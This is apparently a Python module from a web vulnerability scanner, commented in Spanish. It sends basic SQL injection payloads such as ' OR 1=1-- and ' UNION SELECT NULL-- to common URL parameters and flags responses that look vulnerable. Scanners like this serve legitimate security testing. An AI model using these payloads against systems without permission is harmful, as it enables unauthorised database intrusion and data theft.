
import requests
from ai.analyzer import analyze_response
from urllib.parse import urlparse, urlencode

def scan_sqli(base_url, params=["id", "q", "search", "page"]):
    payloads = [
        "' OR 1=1--",
        "' OR '1'='1",
        "';--",
        "\" OR \"1\"=\"1",
        "' UNION SELECT NULL--"
    ]

    print(f"\n[+] Iniciando pruebas básicas de inyección SQL en: {base_url}")

    for param in params:
        for payload in payloads:
            query = {param: payload}
            test_url = f"{base_url}?{urlencode(query)}"

            try:
                res = requests.get(test_url, timeout=5)
                resultado = analyze_response(res.text, res.status_code, "sqli")

                if resultado["vulnerable"]:
                    print(f"\n[!] Posible SQLi detectado:")
                    print(f"    → URL: {test_url}")
                    print(f"    → Payload: {payload}")
                    print(f"    → Evidencia: {resultado['evidence']}")
                    break  # Si ya encontró una vulnerabilidad en ese parámetro, sigue al siguiente

            except requests.RequestException as e:
                print(f"[!] Error al hacer la petición a {test_url}: {e}")
